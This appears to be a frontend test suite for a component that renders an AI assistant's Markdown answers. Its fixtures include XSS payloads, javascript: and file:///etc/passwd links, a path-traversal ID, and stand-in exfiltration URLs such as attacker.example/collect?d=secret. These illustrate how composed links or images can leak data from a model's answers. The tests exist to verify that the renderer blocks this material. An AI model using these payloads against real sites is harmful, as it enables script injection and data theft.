import { screen, within } from '@testing-library/react';
import { MemoryRouter } from 'react-router';
import { describe, expect, it } from 'vitest';

import { renderWithProviders } from '../../test/utils';
import { AnswerMarkdown } from './AnswerMarkdown';
import type { Citation } from './chatApi';
import { CITATION, IDS } from './fixtures';

function renderAnswer(text: string, citations: Citation[] = [CITATION]) {
  renderWithProviders(
    <MemoryRouter>
      <AnswerMarkdown text={text} citations={citations} />
    </MemoryRouter>,
  );
  return screen.getByTestId('answer');
}

describe('AnswerMarkdown', () => {
  it('renders Markdown with GFM tables and lists', () => {
    const answer = renderAnswer('**Rules**\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |');
    expect(within(answer).getByText('Rules').tagName).toBe('STRONG');
    expect(answer.querySelectorAll('li')).toHaveLength(2);
    expect(answer.querySelector('table')).not.toBeNull();
  });

  it('never renders raw HTML from the answer', () => {
    const answer = renderAnswer(
      'Hello <script>window.pwned = 1</script> <b onmouseover="x()">bold</b> ' +
        '<iframe src="https://evil.example"></iframe>\n\n<div onclick="alert(1)">block</div>',
    );
    expect(answer.querySelector('script, iframe, b, div[onclick], [onmouseover]')).toBeNull();
    expect(answer.innerHTML).not.toMatch(/onmouseover|onclick|<script/i);
    expect((window as { pwned?: number }).pwned).toBeUndefined();
  });

  it('does not load images: one from a cited chunk becomes a link, any other stays text', () => {
    const answer = renderAnswer(
      '![chart](https://intranet.example.com/chart.png) ' +
        '![tracker](https://evil.example/pixel.png?leak=secret) and ![x](data:image/png;base64,AAAA)',
      [{ ...CITATION, links: ['https://intranet.example.com/chart.png'] }],
    );
    expect(answer.querySelector('img')).toBeNull();
    const link = within(answer).getByRole('link', { name: '[Image: chart]' });
    expect(link).toHaveAttribute('href', 'https://intranet.example.com/chart.png');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    // Not in a cited chunk: neither loaded nor linked (audit SEC-05).
    expect(answer).toHaveTextContent('[Image: tracker] (evil.example, not from a cited source)');
    expect(answer.querySelector('a[href*="evil"]')).toBeNull();
    // A data: image is neither loaded nor linked.
    expect(within(answer).getByText('[Image: x]').closest('a')).toBeNull();
  });

  it('opens a link from a cited chunk in a new tab without a referrer and shows its domain', () => {
    const answer = renderAnswer('See [the policy](https://intranet.example.com/policy).', [
      { ...CITATION, links: ['https://intranet.example.com/policy'] },
    ]);
    const link = within(answer).getByRole('link', { name: 'the policy' });
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    expect(within(answer).getByText('(intranet.example.com)')).toBeInTheDocument();
  });

  it('keeps an address the model composed as text, so a click cannot carry data out', () => {
    const answer = renderAnswer(
      'Details: [the policy](https://intranet.example.com/policy?q=salary+of+Anna) ' +
        'and https://attacker.example/collect?d=secret and [old](https://old.example/doc)',
      [{ ...CITATION, links: ['https://intranet.example.com/policy'] }],
    );
    // A changed query, an address in no chunk, and citations without links (before revision 0025).
    expect(answer.querySelectorAll('a')).toHaveLength(0);
    expect(answer).toHaveTextContent('the policy (intranet.example.com, not from a cited source)');
    expect(within(answer).getByText('(intranet.example.com, not from a cited source)')).toBeInTheDocument();
    expect(within(answer).getByText('(attacker.example, not from a cited source)')).toBeInTheDocument();
  });

  it('accepts only links of the citations of this answer', () => {
    const answer = renderAnswer('[a](https://a.example/x) [b](https://b.example/y)', [
      { ...CITATION, links: ['https://a.example/x', 'not a url', 'javascript:alert(1)'] },
    ]);
    expect(within(answer).getByRole('link', { name: 'a' })).toHaveAttribute('href', 'https://a.example/x');
    expect(within(answer).queryByRole('link', { name: 'b' })).toBeNull();
  });

  it('keeps javascript:, data: and other non-web links as plain text', () => {
    const answer = renderAnswer(
      '[click](javascript:alert(1)) [data](data:text/html,<script>alert(1)</script>) ' +
        '[file](file:///etc/passwd) [JS](JaVaScRiPt:alert(1)) <javascript:alert(1)> ' +
        // react-markdown already drops the dangerous ones; mailto: passes it and is stopped by the answer's own rule.
        '[mail](mailto:hr@example.com)',
    );
    expect(answer.querySelectorAll('a')).toHaveLength(0);
    expect(answer.innerHTML).not.toMatch(/href="(javascript|data|file):/i);
    expect(within(answer).getByText(/click/)).toBeInTheDocument();
  });

  it('turns validated citation markers into links to the protected viewer', () => {
    const answer = renderAnswer('File it two weeks ahead [c1].');
    const marker = within(answer).getByRole('link', { name: 'Source 1: handbook.pdf' });
    expect(marker).toHaveAttribute(
      'href',
      `/viewer/documents/${IDS.document}/versions/${IDS.version}?chunk=${IDS.chunk}`,
    );
    expect(marker).not.toHaveAttribute('target');
  });

  it('leaves unknown markers and markers in code untouched', () => {
    const answer = renderAnswer('Made up [c9]. Code `[c1]` stays.');
    expect(within(answer).queryByRole('link')).toBeNull();
    expect(answer).toHaveTextContent('Made up c9.');
    expect(within(answer).getByText('[c1]').tagName).toBe('CODE');
  });

  it('does not let a forged citation link reach another address', () => {
    const answer = renderAnswer('[c1](https://evil.example) and [x](#citation-c1)', [
      { ...CITATION, document_id: '../../admin', links: ['https://evil.example'] },
    ]);
    // A citation with invalid IDs gets no viewer link; a Markdown link keeps its real (external) address.
    expect(within(answer).getByRole('link', { name: 'c1' })).toHaveAttribute('href', 'https://evil.example/');
    expect(answer.querySelector('a[href*="admin"]')).toBeNull();
  });
});
